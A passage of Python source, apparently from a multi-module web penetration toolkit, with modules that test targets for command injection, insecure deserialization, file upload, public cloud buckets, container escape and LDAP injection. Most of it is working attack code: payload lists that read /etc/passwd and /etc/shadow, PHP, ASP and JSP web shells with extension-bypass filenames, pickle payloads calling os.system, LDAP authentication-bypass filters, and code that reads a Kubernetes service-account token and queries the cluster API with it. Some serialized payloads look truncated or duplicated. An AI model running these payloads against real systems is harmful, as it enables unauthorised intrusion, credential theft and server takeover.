        out("  [!] URL must contain a parameter (e.g. ?ip=127.0.0.1)", C.R)
        return

    out(f"Testing command injection on {url}...\n", C.Y)

    # Command injection payloads
    payloads = {
        'Basic': [
            '; id',
            '| id',
            '|| id',
            '& id',
            '&& id',
            '`id`',
            '$(id)',
            '; whoami',
            '| whoami',
            '; uname -a',
        ],
        'Chaining': [
            '; cat /etc/passwd',
            '| cat /etc/passwd',
            '; ls -la /',
            '| ls -la /',
            '; net user',
            '| net user',
            '; ipconfig',
            '| ipconfig',
            '; systeminfo',
        ],
        'Bypass': [
            '%0aid',
            '%0a%0did',
            '\\n id',
            '\\r\\n id',
            ';\\n id',
            '||\\n id',
            ';{id}',
            ';id;',
        ],
        'Time-Based': [
            '; sleep 5',
            '| sleep 5',
            '; timeout 5',
            '| timeout 5',
            '; ping -c 5 127.0.0.1',
        ],
        'File Read': [
            '; cat /etc/passwd',
            '| cat /etc/shadow',
            '; type C:\\Windows\\win.ini',
            '| type C:\\Windows\\System32\\drivers\\etc\\hosts',
        ],
    }

    # Command output patterns
    cmd_patterns = {
        'Linux id': r'uid=\d+\(.*\)\s+gid=\d+\(.*\)',
        'Linux whoami': r'^[a-z_][a-z0-9_-]*[\$]?\s*$',
        'Linux uname': r'Linux\s+.*\s+#\d+\s+.*\s+(x86_64|i686|i386)',
        'Linux passwd': r'root:.*:0:0:',
        'Windows whoami': r'^[a-z0-9\\-]+$',
        'Windows systeminfo': r'OS Name:.*Windows',
        'Windows net user': r'User accounts for.*',
    }

    vulns = []
    t0 = time.time()

    for attack_type, payload_list in payloads.items():
        out(f"  Testing {attack_type} ({len(payload_list)} payloads)...", C.CY + C.BOLD)

        for payload in payload_list:
            try:
                # Inject payload
                if '&' in url:
                    base, rest = url.split('&', 1)
                    param_name, param_val = base.split('=')
                    test_url = f"{param_name}={requests.utils.quote(param_val + payload)}&{rest}"
                else:
                    param_name, param_val = url.split('=')
                    test_url = f"{param_name}={requests.utils.quote(param_val + payload)}"

                r = requests.get(test_url, timeout=8,
                                 headers={'User-Agent':'CmdInject-Tester/1.0'})
                body = r.text

                # Check for command output patterns
                for pattern_name, pattern in cmd_patterns.items():
                    if re.search(pattern, body, re.MULTILINE):
                        vulns.append((attack_type, payload, pattern_name))
                        out(f"  [!!!] CMD INJECTION: {attack_type}", C.R + C.BOLD, indent=4)
                        out(f"    Payload : {payload}", C.R, indent=4)
                        out(f"    Evidence: {pattern_name}", C.R, indent=4)
                        out(f"    Output  : {body[:100]}", C.Y, indent=4)
                        Report.add("Cmd Injection", attack_type, f"{payload} → {pattern_name}", "critical")
                        break

                # Check for time-based (delay)
                if 'time' in attack_type.lower() and r.elapsed.total_seconds() > 4:
                    vulns.append((attack_type, payload, f"Time delay: {r.elapsed.total_seconds():.1f}s"))
                    out(f"  [!!!] TIME-BASED CMDi: {payload}", C.R + C.BOLD, indent=4)
                    out(f"    Response time: {r.elapsed.total_seconds():.1f}s", C.R, indent=4)
                    Report.add("Cmd Injection", "time_based", f"{payload} → {r.elapsed.total_seconds():.1f}s", "critical")

            except:
                pass

    elapsed = time.time() - t0

    out(f"\n  CMD INJECTION RESULTS ({elapsed:.1f}s):", C.CY + C.BOLD)
    out(f"  Payloads tested : {sum(len(v) for v in payloads.values())}", C.W, indent=4)
    out(f"  Vulnerabilities : {len(vulns)}", C.R + C.BOLD if vulns else C.G, indent=4)

    if vulns:
        out(f"\n  ALL CMD INJECTION VULNS:", C.R + C.BOLD)
        for vtype, payload, evidence in vulns:
            out(f"    [{vtype}] {payload}", C.R, indent=4)
            out(f"      → {evidence}", C.Y, indent=4)

        out(f"\n  Remediation:", C.Y)
        out(f"  1. Never pass user input to shell commands", C.W, indent=4)
        out(f"  2. Use language-specific APIs instead of system()", C.W, indent=4)
        out(f"  3. Input validation (whitelist allowed chars)", C.W, indent=4)
        out(f"  4. Escape shell metacharacters", C.W, indent=4)

    Report.score("Cmd Injection", max(0, 100 - len(vulns) * 25))

# ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
# MODULE 52: DESERIALIZATION VULNERABILITY TESTER (Attack)
# ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
def mod_deserialization():
    """Test for insecure deserialization vulnerabilities (Java, PHP, Python, .NET)"""
    header("MODULE 52 — DESERIALIZATION VULNERABILITY TESTER")
    url = input("  Target URL (accepts serialized data): ").strip()
    if not url.startswith('http'): url = 'https://' + url

    out(f"Testing deserialization vulnerabilities on {url}...\n", C.Y)

    vulns = []

    # PHP deserialization payloads
    php_payloads = {
        'Object Injection': 'O:8:"stdClass":0:{}',
        'Array Injection': 'a:1:{s:4:"test";s:5:"value";}',
        'Magic Method': 'O:10:"TestObject":1:{s:4:"data";s:5:"value";}',
    }

    # Java deserialization (Base64 encoded gadget chains)
    java_payloads = {
        'CommonsCollections1': 'rO0ABXNyABFqYXZhLnV0aWwuSGFzaE1hcAUH2oHb+YMAAkYACmxvYWRGYWN0b3JIAAl0aHJlc2hvbGR4cD9AAAAAAAAAdwgAAABQeAAAAAIAAXQAA',
        'URLDNS': 'rO0ABXNyABFqYXZhLnV0aWwuSGFzaE1hcAUH2oHb+YMAAkYACmxvYWRGYWN0b3JIAAl0aHJlc2hvbGR4cD9AAAAAAAAAdwgAAABQeAAAAAIAAXQAA',
    }

    # Python pickle (Base64)
    python_payloads = {
        'os.system': 'gASVBwAAAAAAAACMBXBvc2l4lIwGc3lzdGVtlJOUjAhpZJSFlFKULg==',
        'subprocess': 'gASVHwAAAAAAAACMCHN1YnByb2Nlc3OUjARjYWxslJSMCGdldG91dXB1dJSUjAFpZJSFlFKULg==',
    }

    # Test PHP deserialization
    out(f"  Phase 1: PHP Deserialization ({len(php_payloads)} payloads)...", C.CY + C.BOLD)
    for name, payload in php_payloads.items():
        try:
            # Test as GET parameter
            r = requests.get(f"{url}?data={requests.utils.quote(payload)}", timeout=6)
            if 'Fatal error' in r.text or 'unserialize()' in r.text:
                vulns.append(('PHP Deserialize', name, 'HIGH'))
                out(f"  [!!!] PHP Deserialization Error: {name}", C.R + C.BOLD, indent=4)
                out(f"    Payload: {payload}", C.R, indent=4)
                Report.add("Deserialization", "php_error", name, "high")

            # Test as POST data
            r = requests.post(url, data={'data': payload}, timeout=6)
            if 'Fatal error' in r.text or 'unserialize()' in r.text:
                vulns.append(('PHP Deserialize POST', name, 'HIGH'))
                out(f"  [!!!] PHP Deserialization (POST): {name}", C.R + C.BOLD, indent=4)
                Report.add("Deserialization", "php_post_error", name, "high")

        except:
            pass

    # Test Java deserialization
    out(f"\n  Phase 2: Java Deserialization ({len(java_payloads)} payloads)...", C.CY + C.BOLD)
    for name, payload in java_payloads.items():
        try:
            # Test as Base64 parameter
            r = requests.get(f"{url}?data={payload}", timeout=6)
            if 'NotSerializableException' in r.text or 'ClassNotFoundException' in r.text:
                vulns.append(('Java Deserialize', name, 'CRITICAL'))
                out(f"  [!!!] Java Deserialization Error: {name}", C.R + C.BOLD, indent=4)
                out(f"    Payload: {payload[:50]}...", C.R, indent=4)
                Report.add("Deserialization", "java_error", name, "critical")

            # Test as POST with application/x-java-serialized-object
            r = requests.post(url, data=base64.b64decode(payload), timeout=6,
                              headers={'Content-Type':'application/x-java-serialized-object'})
            if r.status_code != 400:
                out(f"  [!] Java endpoint accepts serialized data", C.Y, indent=4)

        except:
            pass

    # Test Python pickle
    out(f"\n  Phase 3: Python Pickle ({len(python_payloads)} payloads)...", C.CY + C.BOLD)
    for name, payload in python_payloads.items():
        try:
            r = requests.get(f"{url}?data={payload}", timeout=6)
            if 'UnpicklingError' in r.text or 'pickle.UnpicklingError' in r.text:
                vulns.append(('Python Pickle', name, 'CRITICAL'))
                out(f"  [!!!] Python Pickle Error: {name}", C.R + C.BOLD, indent=4)
                out(f"    Payload: {payload[:50]}...", C.R, indent=4)
                Report.add("Deserialization", "python_pickle", name, "critical")

        except:
            pass

    # Check for known vulnerable libraries
    out(f"\n  Phase 4: Vulnerable Library Detection...", C.CY + C.BOLD)
    try:
        r = requests.get(url, timeout=6, headers={'User-Agent':'Mozilla/5.0'})
        libs = {
            'commons-collections': 'CommonsCollections gadget chain',
            'commons-beanutils': 'CommonsBeanutils gadget chain',
            'spring-beans': 'Spring Framework deserialization',
            'jackson-databind': 'Jackson polymorphic deserialization',
            'fastjson': 'Fastjson autoType bypass',
            'snakeyaml': 'SnakeYAML unsafe load',
        }
        for lib, desc in libs.items():
            if lib in r.text.lower():
                out(f"  [!] Vulnerable library detected: {lib}", C.R, indent=4)
                out(f"    → {desc}", C.Y, indent=4)
                vulns.append(('Vulnerable Library', lib, 'HIGH'))
                Report.add("Deserialization", f"lib_{lib}", desc, "high")
    except:
        pass

    out(f"\n  DESERIALIZATION TEST RESULTS:", C.CY + C.BOLD)
    out(f"  Vulnerabilities: {len(vulns)}", C.R + C.BOLD if vulns else C.G, indent=4)

    if vulns:
        out(f"\n  ALL DESERIALIZATION VULNS:", C.R + C.BOLD)
        for vtype, name, sev in vulns:
            out(f"    [{sev}] {vtype}: {name}", C.R, indent=4)

        out(f"\n  Remediation:", C.Y)
        out(f"  1. Never deserialize untrusted data", C.W, indent=4)
        out(f"  2. Use allowlists for allowed classes", C.W, indent=4)
        out(f"  3. Implement integrity checks (HMAC)", C.W, indent=4)
        out(f"  4. Update vulnerable libraries", C.W, indent=4)

    Report.score("Deserialization", max(0, 100 - len(vulns) * 25))

# ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
# MODULE 53: INSECURE FILE UPLOAD TESTER (Attack)
# ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
def mod_file_upload():
    """Test for insecure file upload vulnerabilities (extension bypass, MIME type, etc.)"""
    header("MODULE 53 — INSECURE FILE UPLOAD TESTER")
    url = input("  Target upload URL: ").strip()
    if not url.startswith('http'): url = 'https://' + url

    out(f"Testing file upload security on {url}...\n", C.Y)

    vulns = []

    # Malicious file payloads
    files_to_test = {
        'PHP Shell': ('shell.php', '<?php system($_GET["cmd"]); ?>', 'application/x-php'),
        'PHP Double Ext': ('shell.php.jpg', '<?php system($_GET["cmd"]); ?>', 'image/jpeg'),
        'PHP Null Byte': ('shell.php%00.jpg', '<?php system($_GET["cmd"]); ?>', 'image/jpeg'),
        'ASP Shell': ('shell.asp', '<% execute request("cmd") %>', 'application/x-asp'),
        'ASPX Shell': ('shell.aspx', '<%@ Page Language="JScript"%><%eval(Request.Item["cmd"])%>', 'application/x-asp'),
        'JSP Shell': ('shell.jsp', '<% Runtime.getRuntime().exec(request.getParameter("cmd")); %>', 'application/x-jsp'),
        'SVG XSS': ('xss.svg', '<svg xmlns="http://www.w3.org/2000/svg"><script>alert(1)</script></svg>', 'image/svg+xml'),
        'HTML XSS': ('xss.html', '<script>alert(document.domain)</script>', 'text/html'),
        'Large File': ('large.txt', 'A' * 10000000, 'text/plain'),  # 10MB
    }

    # Extension bypass techniques
    bypass_techniques = [
        ('Case Variation', 'shell.PhP'),
        ('Double Extension', 'shell.php.jpg'),
        ('Null Byte', 'shell.php%00.jpg'),
        ('Space Suffix', 'shell.php '),
        ('Dot Suffix', 'shell.php.'),
        ('Alternate Stream', 'shell.php::$DATA'),
        ('HTACCESS', '.htaccess'),
        ('User.ini', '.user.ini'),
    ]

    # Test each malicious file
    out(f"  Phase 1: Malicious File Upload ({len(files_to_test)} files)...", C.CY + C.BOLD)
    for name, (filename, content, mime) in files_to_test.items():
        try:
            files = {'file': (filename, content, mime)}
            r = requests.post(url, files=files, timeout=10)

            # Check if upload succeeded
            if r.status_code in (200, 201, 302):
                if 'success' in r.text.lower() or 'uploaded' in r.text.lower():
                    vulns.append(('File Upload', f"{name} ({filename})", 'CRITICAL'))
                    out(f"  [!!!] Upload SUCCESS: {name}", C.R + C.BOLD, indent=4)
                    out(f"    Filename: {filename}", C.R, indent=4)
                    out(f"    Size    : {len(content)} bytes", C.R, indent=4)
                    Report.add("File Upload", name, f"{filename} uploaded", "critical")

                    # Try to access uploaded file
                    upload_url = f"{url.rsplit('/', 1)[0]}/uploads/{filename}"
                    try:
                        r2 = requests.get(upload_url, timeout=5)
                        if r2.status_code == 200:
                            out(f"    Accessible: {upload_url}", C.R + C.BOLD, indent=4)
                            vulns.append(('File Access', upload_url, 'CRITICAL'))
                    except:
                        pass

            # Check for weak error messages
            if 'error' in r.text.lower() and ('extension' in r.text.lower() or 'type' in r.text.lower()):
                out(f"  [!] Weak validation: {name}", C.Y, indent=4)
                out(f"    Response: {r.text[:100]}", C.DIM, indent=4)

        except:
            pass

    # Test extension bypass techniques
    out(f"\n  Phase 2: Extension Bypass ({len(bypass_techniques)} techniques)...", C.CY + C.BOLD)
    for technique, filename in bypass_techniques:
        try:
            content = '<?php system("id"); ?>'
            files = {'file': (filename, content, 'application/x-php')}
            r = requests.post(url, files=files, timeout=8)

            if r.status_code in (200, 201) and ('success' in r.text.lower() or 'uploaded' in r.text.lower()):
                vulns.append(('Extension Bypass', f"{technique} ({filename})", 'CRITICAL'))
                out(f"  [!!!] Bypass SUCCESS: {technique}", C.R + C.BOLD, indent=4)
                out(f"    Filename: {filename}", C.R, indent=4)
                Report.add("File Upload", f"bypass_{technique}", filename, "critical")

        except:
            pass

    # Test MIME type bypass
    out(f"\n  Phase 3: MIME Type Bypass...", C.CY + C.BOLD)
    mime_bypasses = [
        ('image/gif', '<?php system("id"); ?>'),
        ('image/jpeg', '<?php system("id"); ?>'),
        ('image/png', '<?php system("id"); ?>'),
        ('image/svg+xml', '<svg onload=alert(1)>'),
    ]
    for mime, content in mime_bypasses:
        try:
            files = {'file': ('shell.php', content, mime)}
            r = requests.post(url, files=files, timeout=8)
            if r.status_code in (200, 201) and 'success' in r.text.lower():
                vulns.append(('MIME Bypass', mime, 'HIGH'))
                out(f"  [!!!] MIME Bypass: {mime}", C.R + C.BOLD, indent=4)
                Report.add("File Upload", f"mime_{mime}", "bypassed", "high")
        except:
            pass

    out(f"\n  FILE UPLOAD TEST RESULTS:", C.CY + C.BOLD)
    out(f"  Vulnerabilities: {len(vulns)}", C.R + C.BOLD if vulns else C.G, indent=4)

    if vulns:
        out(f"\n  ALL UPLOAD VULNS:", C.R + C.BOLD)
        for vtype, name, sev in vulns:
            out(f"    [{sev}] {vtype}: {name}", C.R, indent=4)

        out(f"\n  Remediation:", C.Y)
        out(f"  1. Whitelist allowed extensions (jpg, png, pdf)", C.W, indent=4)
        out(f"  2. Rename uploaded files (random UUID)", C.W, indent=4)
        out(f"  3. Store outside web root", C.W, indent=4)
        out(f"  4. Scan files with antivirus", C.W, indent=4)
        out(f"  5. Set Content-Disposition: attachment", C.W, indent=4)

    Report.score("File Upload", max(0, 100 - len(vulns) * 20))

# ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
# MODULE 54: CLOUD STORAGE ENUMERATION (Recon)
# ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
def mod_cloud_storage():
    """Enumerate and test cloud storage buckets (S3, Azure Blob, GCP Storage)"""
    header("MODULE 54 — CLOUD STORAGE ENUMERATION")
    out("[1] AWS S3 Bucket Enumeration", C.W)
    out("[2] Azure Blob Storage", C.W)
    out("[3] GCP Cloud Storage", C.W)
    out("[4] Common Bucket Names", C.W)

    choice = input("\n  Choice: ").strip()
    target = input("  Target (domain or bucket name): ").strip()
    if not target:
        return

    out(f"\n  Enumerating cloud storage for {target}...\n", C.Y)

    vulns = []

    # Common bucket name patterns
    common_buckets = [
        f'{target}', f'{target}-backup', f'{target}-dev', f'{target}-prod',
        f'{target}-staging', f'{target}-test', f'{target}-data', f'{target}-logs',
        f'{target}-assets', f'{target}-media', f'{target}-static', f'{target}-files',
        f'{target}-uploads', f'{target}-images', f'{target}-docs', f'{target}-private',
        f'{target}-internal', f'{target}-temp', f'{target}-old', f'{target}-archive',
        f'data-{target}', f'backup-{target}', f'logs-{target}', f'static-{target}',
    ]

    if choice == '1':
        # AWS S3
        out(f"  Testing {len(common_buckets)} S3 bucket names...", C.CY + C.BOLD)
        for bucket in common_buckets:
            try:
                # Check if bucket exists
                url = f"https://{bucket}.s3.amazonaws.com/"
                r = requests.get(url, timeout=5)

                if r.status_code == 200:
                    vulns.append(('S3 Bucket', bucket, 'CRITICAL'))
                    out(f"  [!!!] PUBLIC S3 BUCKET: {bucket}", C.R + C.BOLD, indent=4)
                    out(f"    URL: {url}", C.R, indent=4)
                    Report.add("Cloud Storage", f"s3_{bucket}", "Public bucket", "critical")

                    # Check for listing
                    if '<ListBucketResult' in r.text:
                        vulns.append(('S3 Listing', bucket, 'CRITICAL'))
                        out(f"    [!!!] Bucket listing ENABLED!", C.R + C.BOLD, indent=4)

                        # Count objects
                        keys = r.text.count('<Key>')
                        out(f"    Objects found: {keys}", C.R, indent=4)
                        Report.add("Cloud Storage", f"s3_{bucket}_list", f"{keys} objects", "critical")

                elif r.status_code == 403:
                    out(f"  [+] {bucket}: Exists but private", C.G, indent=4)
                elif r.status_code == 404:
                    pass  # Bucket doesn't exist

            except:
                pass

    elif choice == '2':
        # Azure Blob
        out(f"  Testing Azure Blob Storage...", C.CY + C.BOLD)
        for bucket in common_buckets:
            try:
                url = f"https://{bucket}.blob.core.windows.net/"
                r = requests.get(url, timeout=5)

                if r.status_code == 200:
                    vulns.append(('Azure Blob', bucket, 'CRITICAL'))
                    out(f"  [!!!] PUBLIC AZURE BLOB: {bucket}", C.R + C.BOLD, indent=4)
                    out(f"    URL: {url}", C.R, indent=4)
                    Report.add("Cloud Storage", f"azure_{bucket}", "Public blob", "critical")

                elif 'AuthenticationFailed' not in r.text:
                    out(f"  [+] {bucket}: Exists", C.Y, indent=4)

            except:
                pass

    elif choice == '3':
        # GCP Storage
        out(f"  Testing GCP Cloud Storage...", C.CY + C.BOLD)
        for bucket in common_buckets:
            try:
                url = f"https://storage.googleapis.com/{bucket}"
                r = requests.get(url, timeout=5)

                if r.status_code == 200:
                    vulns.append(('GCP Bucket', bucket, 'CRITICAL'))
                    out(f"  [!!!] PUBLIC GCP BUCKET: {bucket}", C.R + C.BOLD, indent=4)
                    out(f"    URL: {url}", C.R, indent=4)
                    Report.add("Cloud Storage", f"gcp_{bucket}", "Public bucket", "critical")

            except:
                pass

    elif choice == '4':
        # Test all three providers
        out(f"  Testing all cloud providers...", C.CY + C.BOLD)
        for bucket in common_buckets[:10]:  # Top 10
            # S3
            try:
                r = requests.get(f"https://{bucket}.s3.amazonaws.com/", timeout=3)
                if r.status_code == 200:
                    vulns.append(('S3', bucket, 'CRITICAL'))
                    out(f"  [!!!] S3: {bucket}", C.R + C.BOLD, indent=4)
            except:
                pass

            # Azure
            try:
                r = requests.get(f"https://{bucket}.blob.core.windows.net/", timeout=3)
                if r.status_code == 200:
                    vulns.append(('Azure', bucket, 'CRITICAL'))
                    out(f"  [!!!] Azure: {bucket}", C.R + C.BOLD, indent=4)
            except:
                pass

            # GCP
            try:
                r = requests.get(f"https://storage.googleapis.com/{bucket}", timeout=3)
                if r.status_code == 200:
                    vulns.append(('GCP', bucket, 'CRITICAL'))
                    out(f"  [!!!] GCP: {bucket}", C.R + C.BOLD, indent=4)
            except:
                pass

    out(f"\n  CLOUD STORAGE RESULTS:", C.CY + C.BOLD)
    out(f"  Public buckets: {len(vulns)}", C.R + C.BOLD if vulns else C.G, indent=4)

    if vulns:
        out(f"\n  ALL PUBLIC BUCKETS:", C.R + C.BOLD)
        for provider, bucket, sev in vulns:
            out(f"    [{provider}] {bucket}", C.R, indent=4)

        out(f"\n  Remediation:", C.Y)
        out(f"  1. Set bucket policies to deny public access", C.W, indent=4)
        out(f"  2. Enable Block Public Access", C.W, indent=4)
        out(f"  3. Use IAM roles instead of ACLs", C.W, indent=4)
        out(f"  4. Enable access logging", C.W, indent=4)

    Report.score("Cloud Storage", max(0, 100 - len(vulns) * 25))

# ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
# MODULE 55: CONTAINER ESCAPE CHECKER (Forensics)
# ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
def mod_container_escape():
    """Check for container escape vulnerabilities (Docker, Kubernetes)"""
    header("MODULE 55 — CONTAINER ESCAPE CHECKER")
    out("[1] Docker Container Escape", C.W)
    out("[2] Kubernetes Pod Escape", C.W)
    out("[3] Check All (Auto-detect)", C.W)

    choice = input("\n  Choice: ").strip()

    out(f"\n  Checking for container escape vulnerabilities...\n", C.Y)

    vulns = []

    if choice in ('1', '3'):
        # Docker checks
        out(f"  Docker Container Checks:", C.CY + C.BOLD)

        # Check 1: Privileged mode
        out(f"  [1] Privileged Mode:", C.Y)
        try:
            with open('/proc/self/status', 'r') as f:
                status = f.read()
                if 'CapEff:\t0000003fffffffff' in status:
                    vulns.append(('Docker Privileged', 'Full capabilities', 'CRITICAL'))
                    out(f"  [!!!] Container running in PRIVILEGED mode!", C.R + C.BOLD, indent=4)
                    out(f"    → Can access host devices, mount filesystems, load kernel modules", C.R, indent=4)
                    Report.add("Container Escape", "privileged", "Full capabilities", "critical")
        except:
            pass

        # Check 2: Docker socket mount
        out(f"  [2] Docker Socket Mount:", C.Y)
        if os.path.exists('/var/run/docker.sock'):
            vulns.append(('Docker Socket', 'Mounted', 'CRITICAL'))
            out(f"  [!!!] Docker socket is MOUNTED!", C.R + C.BOLD, indent=4)
            out(f"    → Can create privileged containers, escape to host", C.R, indent=4)
            Report.add("Container Escape", "docker_socket", "Mounted", "critical")

        # Check 3: Sensitive host directories
        out(f"  [3] Host Directory Mounts:", C.Y)
        sensitive_dirs = ['/proc', '/sys', '/dev', '/boot', '/lib/modules', '/etc']
        for d in sensitive_dirs:
            if os.path.exists(d) and os.access(d, os.W_OK):
                vulns.append(('Host Mount', d, 'HIGH'))
                out(f"  [!] Writable host mount: {d}", C.R, indent=4)
                Report.add("Container Escape", f"mount_{d}", "Writable", "high")

        # Check 4: PID namespace
        out(f"  [4] PID Namespace:", C.Y)
        try:
            with open('/proc/1/cgroup', 'r') as f:
                cgroup = f.read()
                if 'docker' in cgroup and '/init.scope' not in cgroup:
                    out(f"  [!] PID namespace shared with host", C.R, indent=4)
                    vulns.append(('PID Namespace', 'Shared', 'HIGH'))
        except:
            pass

        # Check 5: AppArmor/Seccomp
        out(f"  [5] Security Profiles:", C.Y)
        try:
            with open('/proc/self/status', 'r') as f:
                status = f.read()
                if 'Seccomp:\t0' in status:
                    vulns.append(('Seccomp', 'Disabled', 'HIGH'))
                    out(f"  [!] Seccomp DISABLED", C.R, indent=4)
                if 'NoNewPrivs:\t0' in status:
                    out(f"  [!] no_new_privs not set", C.Y, indent=4)
        except:
            pass

    if choice in ('2', '3'):
        # Kubernetes checks
        out(f"\n  Kubernetes Pod Checks:", C.CY + C.BOLD)

        # Check 1: Service account token
        out(f"  [1] Service Account Token:", C.Y)
        token_path = '/var/run/secrets/kubernetes.io/serviceaccount/token'
        if os.path.exists(token_path):
            try:
                with open(token_path, 'r') as f:
                    token = f.read()
                vulns.append(('K8s Token', 'Accessible', 'HIGH'))
                out(f"  [!] Service account token found", C.R, indent=4)
                out(f"    Token: {token[:50]}...", C.DIM, indent=4)
                Report.add("Container Escape", "k8s_token", "Accessible", "high")

                # Check permissions
                try:
                    import urllib3
                    urllib3.disable_warnings()
                    api = 'https://kubernetes.default.svc/api/v1/namespaces'
                    headers = {'Authorization': f'Bearer {token}'}
                    r = requests.get(api, headers=headers, verify=False, timeout=3)
                    if r.status_code == 200:
                        vulns.append(('K8s API', 'Accessible', 'CRITICAL'))
                        out(f"  [!!!] Kubernetes API accessible!", C.R + C.BOLD, indent=4)
                        out(f"    → Can create privileged pods, escape to node", C.R, indent=4)
                        Report.add("Container Escape", "k8s_api", "Accessible", "critical")
                except:
                    pass
            except:
                pass

        # Check 2: Pod security policy
        out(f"  [2] Pod Security Context:", C.Y)
        try:
            import urllib3
            urllib3.disable_warnings()
            token_path = '/var/run/secrets/kubernetes.io/serviceaccount/token'
            if os.path.exists(token_path):
                with open(token_path, 'r') as f:
                    token = f.read()
                namespace = open('/var/run/secrets/kubernetes.io/serviceaccount/namespace').read()
                api = f'https://kubernetes.default.svc/api/v1/namespaces/{namespace}/pods'
                headers = {'Authorization': f'Bearer {token}'}
                r = requests.get(api, headers=headers, verify=False, timeout=3)
                if r.status_code == 200:
                    pods = r.json().get('items', [])
                    for pod in pods:
                        spec = pod.get('spec', {})
                        if spec.get('hostPID') or spec.get('hostNetwork') or spec.get('hostIPC'):
                            vulns.append(('K8s Host Namespace', pod['metadata']['name'], 'CRITICAL'))
                            out(f"  [!!!] Pod {pod['metadata']['name']} shares host namespace", C.R + C.BOLD, indent=4)
                            Report.add("Container Escape", f"k8s_{pod['metadata']['name']}", "Host namespace", "critical")
        except:
            pass

    out(f"\n  CONTAINER ESCAPE RESULTS:", C.CY + C.BOLD)
    out(f"  Vulnerabilities: {len(vulns)}", C.R + C.BOLD if vulns else C.G, indent=4)

    if vulns:
        out(f"\n  ALL ESCAPE VECTORS:", C.R + C.BOLD)
        for vtype, detail, sev in vulns:
            out(f"    [{sev}] {vtype}: {detail}", C.R, indent=4)

        out(f"\n  Remediation:", C.Y)
        out(f"  1. Never run containers in privileged mode", C.W, indent=4)
        out(f"  2. Don't mount Docker socket", C.W, indent=4)
        out(f"  3. Use read-only root filesystem", C.W, indent=4)
        out(f"  4. Enable Seccomp and AppArmor profiles", C.W, indent=4)
        out(f"  5. Drop all capabilities", C.W, indent=4)
        out(f"  6. Use Pod Security Policies (K8s)", C.W, indent=4)

    Report.score("Container Escape", max(0, 100 - len(vulns) * 20))

# ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
# MODULE 56: LDAP INJECTION TESTER (Attack)
# ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
def mod_ldap_injection():
    """Test LDAP endpoints for injection vulnerabilities"""
    header("MODULE 56 — LDAP INJECTION TESTER")
    url = input("  Target URL with LDAP parameter (e.g. http://target/ldap?user=admin): ").strip()
    if not url.startswith('http'): url = 'https://' + url
    if '=' not in url:
        out("  [!] URL must contain a parameter (e.g. ?user=admin)", C.R)
        return

    out(f"Testing LDAP injection on {url}...\n", C.Y)

    # LDAP injection payloads
    payloads = {
        'Auth Bypass': [
            "*)(uid=*))(|(uid=*",
            "*/*",
            "*|",
            "admin)(&)",
            "admin))((|",
            "*)(objectClass=*",
            "admin)(|(password=*))(|(password=*",
        ],
        'Data Extraction': [
            "*)(mail=*))(|(mail=*",
            "*)(cn=*))(|(cn=*",
            "*)(sn=*))(|(sn=*",
            "*)(telephoneNumber=*))(|(telephoneNumber=*",
            "*)(description=*))(|(description=*",
        ],
        'Blind LDAP': [
            "admin)(objectClass=*)",
            "admin)(!(objectClass=*))",
            "*)(objectClass=person",
            "*)(objectClass=organizationalUnit",
        ],
        'LDAP Filter Injection': [
            "*)(|(userPassword=*))(|(userPassword=*",
            "*))%00",
            "admin\x00injected",
            "admin%26",
        ]
    }

    vulns = []
    base_url = url.split('=')[0] + '='
    param_value = url.split('=')[1]

    out(f"  Base URL: {base_url}", C.W)
    out(f"  Parameter: {param_value}\n", C.W)

    for category, payload_list in payloads.items():
        out(f"  [*] {category}:", C.CY)
        for payload in payload_list:
            try:
                test_url = base_url + requests.utils.quote(payload)
                r = requests.get(test_url, timeout=8, allow_redirects=False)
                
                # Check for LDAP-related errors or successful injection
                indicators = ['ldap', 'directory', 'naming', 'javax.naming',
                             'LDAP', 'ldif', 'objectclass', 'entry not found',
                             'Bad search filter', 'Operations error']
                
                found_indicator = [x for x in indicators if x.lower() in r.text.lower()]
                
                if r.status_code == 200 and len(r.text) > 500:
                    out(f"    [+] Payload: {payload[:50]}", C.G)
                    out(f"        Status: {r.status_code} | Size: {len(r.text)} | Indicators: {found_indicator}", C.Y)
                    vulns.append(('Possible LDAP Injection', payload, r.status_code))
                elif found_indicator:
                    out(f"    [+] LDAP indicator found!", C.G)
                    out(f"        Payload: {payload[:50]} | Indicators: {found_indicator}", C.Y)
                    vulns.append(('LDAP Error Disclosure', payload, r.status_code))
                elif r.status_code != 200:
                    out(f"    [-] {payload[:40]}... -> {r.status_code}", C.DIM)
                else:
                    out(f"    [-] {payload[:40]}... -> No change", C.DIM)
            except Exception as e:
                out(f"    [!] Error: {str(e)[:50]}", C.R)

    # Summary
    out(f"\n{'='*60}", C.CY)
    out(f"  LDAP INJECTION RESULTS", C.BOLD + C.CY)
    out(f"  Total payloads: {sum(len(v) for v in payloads.values())}", C.W)
    out(f"  Possible injections: {len(vulns)}", C.G if vulns else C.R)
    
    if vulns:
        out(f"\n  Findings:", C.Y)
        for vtype, payload, code in vulns[:5]:
            out(f"    - [{vtype}] {payload[:50]} (HTTP {code})", C.R)
        out(f"\n  Remediation:", C.Y)
        out(f"  1. Use parameterized LDAP queries", C.W, indent=4)
        out(f"  2. Escape special LDAP characters: * ( ) \\ NUL", C.W, indent=4)
        out(f"  3. Implement input validation", C.W, indent=4)
        out(f"  4. Use LDAP prepared statements", C.W, indent=4)

    Report.score("LDAP Injection", max(0, 100 - len(vulns) * 20))

